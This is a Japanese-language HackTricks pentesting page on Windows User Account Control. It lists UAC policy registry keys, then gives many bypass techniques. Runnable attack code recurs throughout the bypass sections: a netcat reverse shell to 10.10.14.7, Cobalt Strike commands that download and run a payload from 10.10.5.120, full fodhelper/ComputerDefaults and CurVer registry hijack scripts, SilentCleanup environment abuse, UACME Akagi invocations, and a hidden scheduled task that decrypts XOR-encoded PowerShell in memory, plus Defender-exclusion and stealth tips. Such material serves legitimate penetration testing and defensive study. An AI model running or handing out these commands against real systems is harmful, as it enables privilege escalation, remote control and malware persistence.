# <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - ユーザーアカウント制御

{{#include ../../banners/hacktricks-training.md}}

## UAC

[ユーザー アカウント制御 (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works)は、**権限昇格を伴う操作に対する同意プロンプト**を表示する機能です。アプリケーションには異なる`integrity`レベルがあり、**高いレベル**のプログラムは、**システムを危険にさらす可能性のある**タスクを実行できます。UAC が有効になっている場合、管理者が明示的に承認し、アプリケーションやタスクがシステムへの管理者レベルのアクセス権を得て実行できるようにしない限り、アプリケーションとタスクは常に**非管理者アカウントのセキュリティ コンテキストで実行されます**。これは、管理者を意図しない変更から保護する利便性機能ですが、セキュリティ境界とは見なされません。<sup>[[2]](#references)</sup>

整合性レベルの詳細については、次を参照してください。


{{#ref}}
../windows-local-privilege-escalation/integrity-levels.md
{{#endref}}

UAC が有効な場合、管理者ユーザーには 2 つのトークンが付与されます。通常の操作を中程度の整合性で行うための標準ユーザー トークンと、管理者特権を持つトークンです。

[このページ](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works)では、ログオン プロセスやユーザー エクスペリエンス、UAC アーキテクチャを含め、UAC の動作について詳しく説明しています。<sup>[[2]](#references)</sup>管理者はセキュリティ ポリシーを使用して、組織に合わせた UAC の動作をローカル レベル (secpol.msc を使用) で構成したり、Active Directory ドメイン環境でグループ ポリシー オブジェクト (GPO) を通じて構成し、展開したりできます。さまざまな設定については、[こちら](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings)で詳しく説明しています。UAC には、設定可能なグループ ポリシー設定が 10 個あります。以下の表に詳細を示します。

| グループ ポリシーの設定                                                                                                                                                                                                                                                                                                                                                           | レジストリ キー                | 既定の設定                                              |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------- | ------------------------------------------------------------ |
| [ユーザー アカウント制御: ビルトイン Administrator アカウントの管理者承認モード](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-admin-approval-mode-for-the-built-in-administrator-account)                                                                                                           | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\FilterAdministratorToken`   | `0`（無効）                                             |
| [ユーザー アカウント制御: 管理者承認モードの管理者に対する昇格プロンプトの動作](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-administrators-in-admin-approval-mode)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` | `5` (セキュア デスクトップで、Windows 以外のバイナリに対する同意を求める) |
| [ユーザー アカウント制御: 標準ユーザーに対する昇格プロンプトの動作](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-standard-users)                                                                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorUser`  | `1` (セキュア デスクトップで資格情報を求める)         |
| [ユーザー アカウント制御: アプリケーションのインストールを検出し、昇格を求める](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-detect-application-installations-and-prompt-for-elevation)                                                                                                 | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableInstallerDetection`   | `1` (有効。Enterprise では既定で無効)           |
| [ユーザー アカウント制御: 署名され、検証された実行可能ファイルのみを昇格する](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-executables-that-are-signed-and-validated)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ValidateAdminCodeSignatures` | `0`（無効）                                             |
| [ユーザー アカウント制御: セキュリティで保護された場所にインストールされた UIAccess アプリケーションのみを昇格する](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-uiaccess-applications-that-are-installed-in-secure-locations)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableSecureUIAPaths`       | `1`（有効）                                              |
| [ユーザー アカウント制御: すべての管理者を管理者承認モードで実行する](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-run-all-administrators-in-admin-approval-mode)                                                                                                                            | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA`                  | `1`（有効）                                              |
| [ユーザー アカウント制御: UIAccess アプリケーションがセキュリティで保護されたデスクトップを使用せずに昇格を求めることを許可する](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-allow-uiaccess-applications-to-prompt-for-elevation-without-using-the-secure-desktop)                                   | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableUIADesktopToggle`     | `0`（無効）                                             |
| [ユーザー アカウント制御: 昇格を求めるときにセキュリティで保護されたデスクトップに切り替える](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-switch-to-the-secure-desktop-when-prompting-for-elevation)                                                                               | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\PromptOnSecureDesktop`      | `1`（有効）                                              |
| [ユーザー アカウント制御: ファイルおよびレジストリへの書き込み失敗をユーザーごとの場所に仮想化する](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-virtualize-file-and-registry-write-failures-to-per-user-locations)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableVirtualization`       | `1`（有効）                                              |

### <span class="translation-source-anchor" id="policies-for-installing-software-on-windows"></span>Windows でのソフトウェアのインストールに関するポリシー

**ローカル セキュリティ ポリシー**（ほとんどのシステムでは「secpol.msc」）は、既定で**管理者以外のユーザーによるソフトウェアのインストールを防止する**ように構成されています。つまり、管理者以外のユーザーがソフトウェアのインストーラーをダウンロードできても、管理者アカウントがなければ実行できません。

### <span class="translation-source-anchor" id="registry-keys-to-force-uac-to-ask-for-elevation"></span>UAC に昇格を求めさせるレジストリ キー

管理者権限のない標準ユーザーとして、特定の操作を実行しようとしたときに、UAC が「標準」アカウントに**資格情報の入力を求める**ようにできます。この操作には特定の**レジストリ キー**の変更が必要であり、**UAC バイパス**があるか、攻撃者がすでに管理者としてログインしていない限り、管理者権限が必要です。

ユーザーが**Administrators**グループに属している場合でも、これらの変更によって、管理操作を行うには**アカウントの資格情報を再入力**する必要が生じます。

**実際には、昇格トークン、UAC バイパス、またはこれらのキーを変更できる設定ミスをすでに利用できる場合にのみ有効です。そうでなければ、レジストリへの書き込み自体がブロックされます。**

変更が必要なレジストリ キーとエントリは次のとおりです（括弧内は既定値）。

- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`:
  - `ConsentPromptBehaviorUser` = 1 (3)
  - `ConsentPromptBehaviorAdmin` = 1 (5)
  - `PromptOnSecureDesktop` = 1 (1)

ローカル セキュリティ ポリシー ツールを使用して、手動で変更することもできます。変更すると、管理操作の際にユーザーは資格情報の再入力を求められます。

### <span class="translation-source-anchor" id="note"></span>注

**ユーザー アカウント制御はセキュリティ境界ではありません。** したがって、標準ユーザーがローカル権限昇格の脆弱性を悪用せずに、自分のアカウントから脱出して管理者権限を得ることはできません。

### <span class="translation-source-anchor" id="ask-for-full-computer-access-to-a-user"></span>ユーザーに「コンピューターへの完全なアクセス」を求める

```powershell
hostname | Set-Clipboard
Enable-PSRemoting -SkipNetworkProfileCheck -Force

cd C:\Users\hacedorderanas\Desktop
New-PSSession -Name "Case ID: 1527846" -ComputerName hostname
Enter-PSSession -ComputerName hostname
```

### <span class="translation-source-anchor" id="uac-privileges"></span>UAC の特権

- Internet Explorer の保護モードでは、整合性チェックを使用して、高い整合性レベルのプロセス（Web ブラウザーなど）が低い整合性レベルのデータ（一時インターネット ファイル フォルダーなど）にアクセスするのを防ぎます。これは、ブラウザーを低い整合性レベルのトークンで実行することで実現されます。ブラウザーが低い整合性レベルの領域に保存されたデータへのアクセスを試みると、オペレーティング システムはプロセスの整合性レベルを確認し、それに応じてアクセスを許可します。この機能は、リモートコード実行攻撃によってシステム上の機密データにアクセスされるのを防ぐのに役立ちます。
- ユーザーが Windows にログオンすると、システムはユーザーの特権の一覧を含むアクセス トークンを作成します。特権とは、ユーザーの権利と機能を組み合わせたものとして定義されます。トークンにはユーザーの資格情報の一覧も含まれています。これらの資格情報は、コンピューターやネットワーク上のリソースに対してユーザーを認証するために使用されます。

### <span class="translation-source-anchor" id="autoadminlogon"></span>自動管理者ログオン

起動時に特定のユーザーが Windows に自動的にログオンするよう設定するには、**`AutoAdminLogon` レジストリ キー**を設定します。これはキオスク環境やテスト目的に便利です。レジストリにパスワードが保存されるため、セキュリティで保護されたシステムでのみ使用してください。

レジストリ エディターまたは `reg add` を使用して、次のキーを設定します。

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`:
  - `AutoAdminLogon` = 1
  - `DefaultUsername` = ユーザー名
  - `DefaultPassword` = パスワード

通常のログオン動作に戻すには、`AutoAdminLogon` を 0 に設定します。

## <span class="translation-source-anchor" id="uac-bypass"></span>UAC バイパス

> [!TIP]
> 被害者の画面を操作できる場合、UAC バイパスは簡単です。UAC プロンプトが表示されたときに「はい」をクリックするだけです。

UAC バイパスが必要となるのは、次の状況です。**UAC が有効で、プロセスが中程度の整合性レベルで実行されており、ユーザーが Administrators グループに属している**。

**UAC のセキュリティ レベルが最高（常に通知）の場合、他のレベル（既定）の場合よりもバイパスははるかに困難です。**

### <span class="translation-source-anchor" id="fast-triage-from-a-medium-integrity-shell"></span>中程度の整合性レベルのシェルから迅速にトリアージする

バイパスを試す前に、状況が適切かどうかを確認し、ホストのビルドを既知の有効な手法に照らし合わせます。

```powershell
whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop
powershell -c "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR"
schtasks /Query /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

実践的な注意点：
- `EnableLUA=0` の場合、バイパスは不要です。任意の管理者トークンから高い整合性レベルを直接要求できます。
- `ConsentPromptBehaviorAdmin=2` または `5` は、自動昇格／COM ベースのバイパスでよくある状況です。
- `Always Notify`ではハードルが上がりますが、失敗すると決めつけず、対象のビルドで実際に試してください。UACME では、最新の Windows ビルドでも一部の `AlwaysNotify compatible`手法が引き続き追跡されています。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="uac-disabled"></span>UAC が無効

UAC がすでに無効（`ConsentPromptBehaviorAdmin` が **`0`**）であれば、次のような方法で**管理者権限でリバースシェルを実行**できます（高整合性レベル）。

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell 10.10.14.7 4444"
```

#### <span class="translation-source-anchor" id="uac-bypass-with-token-duplication"></span>トークン複製による UAC バイパス

- [https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/](https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/)
- [https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html](https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html)

### <span class="translation-source-anchor" id="local-rpc--reusable-debug-object"></span>ローカル RPC + 再利用可能なデバッグオブジェクト

AppInfo のローカル RPC インターフェイス `201ef99a-7fa0-444c-9399-19ba84f12a1a` では、デバッグを有効にしたプロセスを作成できます。同じスレッド上でデバッグ付きで作成されたプロセスは、そのスレッドのデバッグオブジェクトを共有します。作成時のデバッグイベントには、RPC の戻り値自体が制限付きアクセスしか与えない場合でも、フルアクセスのプロセスハンドルが含まれます。これにより、デバッグオブジェクトの再利用が、Administrators グループに属する中整合性レベルのユーザーにとって UAC を突破する手段になります。<sup>[[11]](#references)[[12]](#references)</sup>

実用的な手順は次のとおりです。<sup>[[11]](#references)[[12]](#references)</sup>

1. ローカル RPC メソッドを（直接、または `NdrAsyncClientCall` 経由で）呼び出し、デバッグを有効にした非昇格の使い捨てプロセスを作成します。
2. `NtQueryInformationProcess` で `ProcessDebugObjectHandle` を照会し、`NtRemoveProcessDebug` でデタッチしてオブジェクトを保持した後、使い捨てプロセスを終了します。
3. 同じ RPC インターフェイスを使って、信頼された自動昇格プロセスを作成し、保存したオブジェクトを `DbgUiSetThreadDebugObject` で呼び出し元スレッドに関連付けます。
4. `WaitForDebugEvent` を呼び出し、`CREATE_PROCESS_DEBUG_EVENT` のプロセスハンドルを取得します。続行する前に、`NtDuplicateObject` で複製します。
5. 複製したハンドルを `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...)` に渡し、拡張スタートアップ情報構造体を使ってペイロードを起動します。これにより、昇格済みプロセスのコンテキストを再利用できると同時に、子プロセスに信頼されているように見える親子関係を与えられます。

自動昇格バイナリだけでなく、次の一連の短い動作を探します。ローカル AppInfo RPC によるプロセス作成、`ProcessDebugObjectHandle` の照会、デバッガーのデタッチと再アタッチ、直後の作成デバッグイベント、ハンドルの複製、そして、記録された親プロセスが、作成 API を実行したプロセスと一致しない子プロセスです。<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="very-basic-uac-bypass-full-file-system-access"></span>**ごく**基本的な UAC「バイパス」（ファイルシステム全体へのアクセス）

Administrators グループに属するユーザーのシェルを持っている場合、SMB 経由で共有されている **C$ を**新しいディスクにローカルでマウントでき、**ファイルシステム内のすべてにアクセス**できます（Administrator のホームフォルダーも含む）。

> [!WARNING]
> **この手法はもう機能しないようです**

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### <span class="translation-source-anchor" id="uac-bypass-with-cobalt-strike"></span>Cobalt Strike による UAC バイパス

Cobalt Strike の手法は、UAC が最高のセキュリティレベルに設定されていない場合にのみ機能します

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
```

**Empire** と **Metasploit** にも、**UAC** を**バイパス**するモジュールがいくつかあります。

### <span class="translation-source-anchor" id="elevated-com-interfaces-icmluautil--cmstplua"></span>昇格された COM インターフェイス（`ICMLuaUtil` / `CMSTPLUA`）

自動昇格する COM オブジェクトは、現在のビルドでも実用的な UAC 攻撃対象であり続けています。`ICMLuaUtil`は、現在の Windows 系統でも動作すると UACME に記録されており、攻撃ツールは、対話型デスクトッププロセスと`CMSTPLUA`を組み合わせるなどして、その手法を進化させ続けています、64 ビットでの実行、場合によっては COM Elevation Moniker を呼び出す前の PEB／プロセスの偽装も組み合わせて<sup>[[3]](#references)</sup>

実践的なヒント：
- ユーザーの**対話型セッション**（通常は`explorer.exe`またはその子プロセス）で**64ビット**プロセスを優先してください。
- 生のシェルで失敗する場合は、単純な`CreateProcess`ラッパーではなく、BOF / UACME の実装から再試行してください。
- 子プロセスは**別の昇格済みプロセス**として実行されると想定してください。多くの BOF は、現在のビーコンをその場で昇格させません。

### KRBUACBypass

ドキュメントとツールは[https://github.com/wh0amitz/KRBUACBypass](https://github.com/wh0amitz/KRBUACBypass)に

### <span class="translation-source-anchor" id="uac-bypass-exploits"></span>UAC バイパスの悪用

[**UACME**](https://github.com/hfiref0x/UACME)は、UAC バイパス手法のコレクションです。Visual Studio または MSBuild でコンパイルしてください。ビルドによって複数の実行ファイル（例：`Source\Akagi\output\x64\Debug\Akagi.exe`）が生成されるため、対象のビルドに適した手法を選択してください。<sup>[[3]](#references)</sup>\
注意してください。一部のバイパス手法は、ユーザーに気づかれる可能性のある、画面に表示されるプログラムやプロンプトを起動します。<sup>[[3]](#references)</sup>

UACME には、各手法が機能し始めた**ビルドバージョン**が記載されています。<sup>[[3]](#references)</sup>対象バージョンに影響する手法を検索できます。

```powershell
PS C:\> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0
```

また、[この](https://en.wikipedia.org/wiki/Windows_10_version_history)ページを使うと、ビルドバージョンから Windows のリリース`1607`を確認できます。

実用的なワークフローとして、まず**ホストのビルドを評価**し、その後に一致する手法を実行します。

```cmd
python main.py --scan uac
Akagi64.exe 33 C:\Windows\System32\cmd.exe
```

- `WinPwnage`は、ローカルのビルドを既知の UAC 手法とすばやく照合するため、使えない PoC をすぐに除外するのに便利です。<sup>[[4]](#references)</sup>
- `UACME`は、バイパス手法を正確なビルドに対応付けるための、公開されている最良のカタログです。バージョン 3.7.1 では手法 83～85 が追加され、その前のリリースでは既存の手法が**Windows 11 25H2**で再テストされました。古い PoC が変更なしで引き続き適用できると決めつけず、手法の一覧とリリースノートを再確認してください。<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="always-notify-capable-wnfuiaccess-chains-uacme-371"></span>Always Notify 対応の WNF/UIAccess チェーン（UACME 3.7.1）

`Always Notify`を有効にしていても、すべての UAC バイパスが防げるわけではありません。UACME 3.7.1 では、ユーザーが制御できる環境変数／プロトコルの状態と、昇格されたスケジュールタスクまたは UIAccess の挙動を組み合わせる、新しい x64 向け手法が 3 つ実装されており、すべて`AlwaysNotify compatible`とされています。<sup>[[3]](#references)[[9]](#references)</sup>

- **83 — UnifiedConsent：** `SystemRoot`をリダイレクトし、WNF によって起動された`\Microsoft\Windows\ConsentUX\UnifiedConsent\UnifiedConsentSyncTask`が、昇格済みの`taskhostw.exe`に`unifiedconsent.dll`をサイドロードさせます。UACME では Windows 10 ビルド 19041 以降が対象とされています。
- **84 — TabTip：** 同じ環境変数のプリミティブを UIAccess を持つ`TabTip.exe`に適用します。ビルドに応じて`windows.storage.dll`、`ApplicationTargetedFeatureDatabase.dll`、または`rsaenh.dll`が読み込まれ、その後、結果として得られる高整合性レベルの UIAccess コンテキストから次の段階へ移行します。UACME では Windows 8.1 / Server 2016 以降が対象とされています。
- **85 — Narrator：** ユーザーごとの`feedback-hub`プロトコルを乗っ取り、`Alt+CapsLock+F`で Narrator を操作し、書き込み可能な`osk.exe`のコピーを起動して`OskSupport.dll`をサイドロードさせます。これには対話型デスクトップが必要で、Windows 10 1809 / Server 2019 以降が対象とされています。

UACME のドキュメントに従ってペイロードユニットと Akagi をビルドした後、対応する手法番号を実行します（省略可能なコマンドの既定値は`cmd.exe`です）。

```cmd
Akagi64.exe 83 C:\Windows\System32\cmd.exe
Akagi64.exe 84 C:\Windows\System32\cmd.exe
Akagi64.exe 85 C:\Windows\System32\cmd.exe
```

手法 84 と 85 は UIAccess／デスクトップとの対話に依存するため、Session 0 や非対話型のサービスシェルからそのまま動作するとは限りません。3 つの手法はいずれも環境変数／プロトコルの状態を操作して DLL を配置します。テスト後は実装を確認し、これらの痕跡を削除してください。<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="quick-assist-webview2-loader-override-always-notify"></span>Quick Assist WebView2 ローダーのオーバーライド（常に通知）

従来型の UAC では、署名済みの UIAccess `QuickAssist.exe` は、**常に通知**に設定されていても、同意を求めるプロンプトなしで起動できます。その WebView2 ローダーは、選択したフォルダーを指す文字列値 `QuickAssist.exe` とともに、ユーザー単位の `HKCU\Software\Policies\Microsoft\Edge\WebView2\BrowserExecutableFolder` オーバーライドを受け付けます。そのフォルダーに `EBWebView\x64\EmbeddedBrowserWebView.dll`（32 ビット版の場合は `x86`）に配置された攻撃者の DLL が含まれていると、その DLL は整合性レベルが「高」の UIAccess プロセス内で読み込まれます。これは**まだ管理者トークンではありません**。管理者権限を得るには、同じデスクトップ上にウィンドウを持つ既存の整合性レベル「高」のプロセスへ移行するか、アクセス可能な昇格済みタスクを起動してそのようなプロセスを作成し、[UIAccess のウィンドウフック／プロセスハンドルの手法](../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md#why-uiaccess-enables-an-admin-protection-escape)を使用します。<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>

元の PoC は WebView2 DLL とバージョンリソースをパッケージ化し、一時的なオーバーライドを書き込み、`ms-quick-assist:` を起動した後、作成したファイルを削除します。PoC とサンプル DLL をビルドし、Quick Assist と WebView2 がインストールされた対話型クライアントセッションでテストしてください。UACME の手法 **81** も別の実装例です。現在の**Administrator Protection**ビルドでも動作すると決めつけないでください。Microsoft は UIAccess の起動にフィルター処理されたシャドウ管理者トークンを使用するよう変更しており、これにより、このローダーオーバーライドに必要だった共有ユーザープロファイルの条件がなくなっています。<sup>[[17]](#references)[[3]](#references)[[19]](#references)</sup>

```cmd
QuickAssist_UAC_Bypass.exe OskSupport.dll
```

### <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack"></span>UACバイパス – fodhelper.exe（レジストリハイジャック）

信頼されたバイナリ`fodhelper.exe`は、最新のWindowsで自動昇格されます。起動すると、下記のユーザーごとのレジストリパスを照会しますが、`DelegateExecute`動詞の検証は行いません。そこにコマンドを仕込むことで、中整合性レベルのプロセス（ユーザーがAdministratorsグループに所属）が、UACプロンプトなしで高整合性レベルのプロセスを起動できます。

fodhelperが照会するレジストリパス：
```text
HKCU\Software\Classes\ms-settings\Shell\Open\command
```

<details>
<summary>PowerShellの手順（ペイロードを設定してから起動）</summary>

```powershell
# Optional: from a 32-bit shell on 64-bit Windows, spawn a 64-bit PowerShell for stability
C:\\Windows\\sysnative\\WindowsPowerShell\\v1.0\\powershell -nop -w hidden -c "$PSVersionTable.PSEdition"

# 1) Create the vulnerable key and values
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null

# 2) Set default command to your payload (example: reverse shell or cmd)
# Replace <BASE64_PS> with your base64-encoded PowerShell (or any command)
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -e <BASE64_PS>" -Force

# 3) Trigger auto-elevation
Start-Process -FilePath "C:\\Windows\\System32\\fodhelper.exe"

# 4) (Recommended) Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open" -Recurse -Force
```

</details>
Notes:
- 現在のユーザーがAdministratorsグループのメンバーで、UACレベルが既定／緩い設定の場合に動作します（追加の制限を伴う「常に通知」は除く）。
- 64ビット版Windows上で32ビットプロセスから64ビット版PowerShellを起動するには、`sysnative`パスを使用します。
- ペイロードには任意のコマンド（PowerShell、cmd、またはEXEのパス）を指定できます。ステルス性を保つため、プロンプトを表示するUIは避けてください。

#### <span class="translation-source-anchor" id="computerdefaultsexe-trigger-for-the-same-ms-settings-handler"></span>同じ`ms-settings`ハンドラーを起動する`ComputerDefaults.exe`

`ComputerDefaults.exe`は、`fodhelper.exe`と同じユーザーごとの`ms-settings\Shell\Open\command`関連付けを解決します。<sup>[[13]](#references)[[14]](#references)</sup>上記の既定コマンドと空の`DelegateExecute`値を設定した後、代替の起動方法として`Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"`を使用してください。レジストリの設定を繰り返す必要はありません。<sup>[[13]](#references)[[14]](#references)</sup>上記の`fodhelper.exe`の説明にある、中整合性レベルの管理者とUACポリシーの前提条件は引き続き適用されます。<sup>[[2]](#references)[[3]](#references)</sup> UACMEでは、この起動方法はWindows 10 RS4（ビルド17134）以降に掲載されています。対象のビルドで動作を確認してください。<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="curverextension-hijack-variant-hkcu-only"></span>CurVer／拡張子のハイジャック亜種（HKCUのみ）

`fodhelper.exe`を悪用する最近のサンプルは、`DelegateExecute`を避け、ユーザーごとの`CurVer`値を介して`ms-settings`のProgIDを**リダイレクト**します。自動昇格されるバイナリは引き続き`HKCU`のハンドラーを解決するため、キーの設定に管理者トークンは必要ありません。<sup>[[5]](#references)</sup>

```powershell
# Point ms-settings to a custom extension (.thm) and map that extension to our payload
New-Item -Path "HKCU:\Software\Classes\.thm\Shell\Open" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\.thm\Shell\Open\command" -Name "(default)" -Value "C:\\ProgramData\\rKXujm.exe" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings" -Name "CurVer" -Value ".thm" -Force

Start-Process "C:\\Windows\\System32\\fodhelper.exe"   # auto-elevates and runs rKXujm.exe
```

昇格後、マルウェアは一般に`HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin`を`0`に設定して**以後のプロンプトを無効化**し、さらに防御回避（例：`Add-MpPreference -ExclusionPath C:\ProgramData`）を行い、高整合性で実行するための永続化を再作成します。典型的な永続化タスクでは、**XOR暗号化されたPowerShellスクリプト**をディスクに保存し、1時間ごとにメモリ上で復号して実行します。<sup>[[5]](#references)</sup>

```powershell
schtasks /create /sc hourly /tn "OneDrive Startup Task" /rl highest /tr "cmd /c powershell -w hidden $d=[IO.File]::ReadAllBytes('C:\ProgramData\VljE\zVJs.ps1');$k=[Text.Encoding]::UTF8.GetBytes('Q');for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$k[$i%$k.Length]};iex ([Text.Encoding]::UTF8.GetString($d))"
```

この亜種もドロッパーを削除してステージング済みのペイロードだけを残すため、検出には **`CurVer`ハイジャック**、`ConsentPromptBehaviorAdmin`の改ざん、Defenderの除外設定の作成、またはPowerShellをメモリ上で復号するスケジュールタスクの監視が必要です。<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="uac-bypass-via-silentcleanup-task-hkcuenvironmentwindir"></span>`HKCU\Environment\windir`を利用した`SilentCleanup`タスク経由のUACバイパス

`SilentCleanup`は`cleanmgr.exe`を最高の権限で起動し、ユーザー環境変数から`%windir%`を展開します。`HKCU\Environment\windir`を制御できれば、その展開先を任意のコマンドにリダイレクトし、同意ダイアログなしで高整合性を得られます。<sup>[[8]](#references)</sup>最近の ビルドでもこの手法を試す価値があります。UACMEでは現在も有効な手法として扱われており、最近の課題追跡によると、Windows 11 24H2では引用符を少し調整するだけでよい可能性があります。<sup>[[3]](#references)</sup>

```cmd
reg add "HKCU\Environment" /v windir /d "cmd.exe /c start powershell.exe" /f
schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
reg delete "HKCU\Environment" /v windir /f
```

そのビルドでタスクがパスを引用符で囲む場合は、引用符で終わるペイロード（例：`cmd.exe"`）を使って再試行してください。テスト後は必ず`HKCU\Environment\windir`をクリーンアップしてください。

#### <span class="translation-source-anchor" id="more-uac-bypass"></span>その他のUACバイパス

UI フロー、COM オブジェクト、またはデスクトップ操作を悪用する従来型の UAC バイパスの多くは、被害者との**完全な対話型セッション**を必要とします。一般的な`nc.exe`シェルや、**Session 0**で実行されるサービスでは、多くの場合不十分です。

多くの場合、**meterpreter**セッションを使えば解決できます。**Session**の値が**1**の**プロセス**に移行します。

![ms-settings をカスタム拡張子（.thm）に関連付け、その拡張子をペイロードにマッピングする - UAC バイパスの詳細：meterpreter セッションを使って実行できます。Session があるプロセスに移行します...](<../../images/image (863).png>)

（_explorer.exe_ で動作するはずです）

### <span class="translation-source-anchor" id="uac-bypass-with-gui"></span>GUI を使った UAC バイパス

**GUI にアクセスできる場合、UAC のプロンプトが表示されたときにそのまま承認できます**。技術的なバイパスは実際には必要ありません。そのため、GUI セッションを取得できれば、UAC による実際上の障壁を回避するには多くの場合それで十分です。

さらに、誰かが使用していた GUI セッション（RDP 経由の可能性もあります）を取得すると、**管理者として実行されているツールがいくつか**あり、そこから、たとえば**管理者として**直接**cmd**を**実行**できます UAC による再確認なしに実行できます。たとえば[**https://github.com/oski02/UAC-GUI-Bypass-appverif**](https://github.com/oski02/UAC-GUI-Bypass-appverif)のようなツールです。こちらのほうが少し**ステルス性が高い**場合があります。

### <span class="translation-source-anchor" id="noisy-brute-force-uac-bypass"></span>ノイズの多いブルートフォースによる UAC バイパス

ノイズが許容される場合は、[**ForceAdmin**](https://github.com/Chainski/ForceAdmin)のようなツールで、ユーザーが承認するまで昇格を繰り返し要求できます。

### <span class="translation-source-anchor" id="your-own-bypass---basic-uac-bypass-methodology"></span>独自のバイパス - UAC バイパスの基本的な手法

